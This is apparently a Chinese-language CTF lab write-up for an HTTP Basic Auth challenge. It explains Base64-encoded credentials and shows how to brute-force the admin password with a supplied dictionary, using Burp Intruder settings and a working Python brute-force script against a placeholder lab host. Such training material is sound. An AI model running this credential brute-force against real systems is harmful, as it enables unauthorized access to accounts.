# 基础认证（Basic Auth）

- **原理**：HTTP Basic 认证把 `用户名:密码` 做 Base64 编码后放进 `Authorization: Basic <base64>` 请求头；Base64 只是编码不是加密，服务端解码核对，通过返回 200，失败继续 401。
- **条件**：受保护页面返回 `401 + WWW-Authenticate: Basic realm="..."`，realm 常直接暗示用户名；题目提供密码字典，可对密码做暴力破解。
- **适用场景**：浏览器弹出“用户名 / 密码”小窗口的站点，只有口令未知、用户名已由 realm 提示时，用字典爆破。

## 题目信息

- **分类**：Web → HTTP 基础认证（Basic access authentication）
- **目标**：拿到 `/flag.html` 里的 flag。
- **附件**：题目提供一个密码字典 txt，用于爆破密码表。

## 环境探测（实测）

1. **首页 / 源码**：提示 flag 在 `/flag.html`。
2. **访问 `/flag.html` 的原始响应**，两个关键信息：
   - `401` = 需要认证才能访问；
   - `realm` 提示 `Do u know admin ?` —— 明确暗示用户名是 `admin`。

## 核心原理：什么是 Basic 认证

HTTP Basic 认证是最简单的一种登录方式，浏览器弹出的“用户名 / 密码”小窗口就是它。流程：

1. 访问受保护页面，服务器回 `401 + WWW-Authenticate: Basic realm="..."`，意思是“先报上名来”；
2. 浏览器弹窗让你输用户名密码；
3. 浏览器把 `用户名:密码` 拼起来，做 Base64 编码，放进请求头：

   ```http
   Authorization: Basic YWRtaW46cGFzc3dvcmQ=
   ```

   解码就是 `admin:password`；
4. 服务器解码、核对，对了就放行（200），错了继续 401。

## 这题的漏洞点

服务器把认证信息明文放在请求头里（只是 Base64 编码，不是加密），而且用户名已经由 realm 提示为 `admin`，只剩密码不知道。题目附件给了一个密码字典——把字典里的密码逐个试，试到哪个能让服务器返回 200，那个就是密码。这就是暴力破解（爆破）。

## 解题步骤

### 第 1 步：抓一个认证请求包

浏览器访问 `/flag.html`，弹出登录框。随便填用户名 `admin`、密码填 `test`（反正是试的），提交。

打开 Burp Suite，开启拦截，重新访问 `/flag.html`（或清空浏览器缓存的认证再访问）。Burp 抓到请求，里面有：

```http
Authorization: Basic YWRtaW46dGVzdA==
```

`YWRtaW46dGVzdA==` 就是 `admin:test` 的 Base64。

### 第 2 步：送到 Intruder 爆破

右键请求 → Send to Intruder。

- **Positions**：把 Base64 那一段 `YWRtaW46dGVzdA==` 选中，点 Add `§` 设为变量；
- **Payloads**：
  - Payload type：Simple list；
  - 关键：因为变量是“整个 `admin:密码` 的 Base64”，需要 Burp 对每条字典先拼前缀、再编码。在 Payload Processing 里加两步：
    1. Add prefix → 输入 `admin:`；
    2. Encode → Base64-encode；
  - Payload Options 里加载题目附件字典（Load 按钮选那个 txt）。

> 也可以换一种更省事的思路：不改 Intruder 的编码，而是把整个 Authorization 头用脚本生成（见下方 Python 版）。

### 第 3 步：开始爆破，找 200

点 Start attack，观察结果：

- 返回 `401` 的 → 密码错；
- 返回 `200`（长度也和 401 不同）的 → 密码正确。

找到那条 200 的请求，右键 → Show response，响应体里就是 flag `ctfhub{...}`。

## 纯 Python 爆破版（不用 Burp，可直接跑）

把附件字典解压成 `pass.txt`，和脚本放同一目录；脚本里的靶机域名换成你自己的，字典文件用题目附件：

```python
import base64
import urllib.request

BASE = "http://challenge-xxx:10800"
URL = BASE + "/flag.html"
USER = "admin"

with open("pass.txt", "r", encoding="utf-8", errors="ignore") as f:
    passwords = [line.strip() for line in f if line.strip()]

for pwd in passwords:
    raw = f"{USER}:{pwd}".encode()
    token = base64.b64encode(raw).decode()
    req = urllib.request.Request(
        URL,
        headers={"Authorization": f"Basic {token}"},
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        if resp.status == 200:
            print(f"[+] 密码正确: {pwd}")
            print(resp.read().decode("utf-8", "replace"))
            break
    except urllib.error.HTTPError as e:
        if e.code != 401:
            print(f"[!] 异常状态码 {e.code}: {pwd}")
else:
    print("[-] 字典中未命中")
```

## 考点总结

1. **用户名是 `admin`**：不是猜的，是 `realm="Do u know admin ?"` 提示的；别用 `root`、`guest` 之类乱试。
2. **Base64 是编码不是加密**：`admin:密码` 编码后一眼能解出来，别以为它安全；爆破时记得 Burp 要配 Payload Processing 做 Base64 编码，否则字典直接发出去全是 401。
3. **认准状态码 200**：401 是错密码，200 才是对的；顺带看响应长度变化更保险。
4. **浏览器会缓存认证**：如果抓不到弹窗，清掉站点数据 / 换无痕窗口再访问。
5. **域名以自己页面为准**：靶机重置后 challenge id 会变。

- **Flag**：`________`
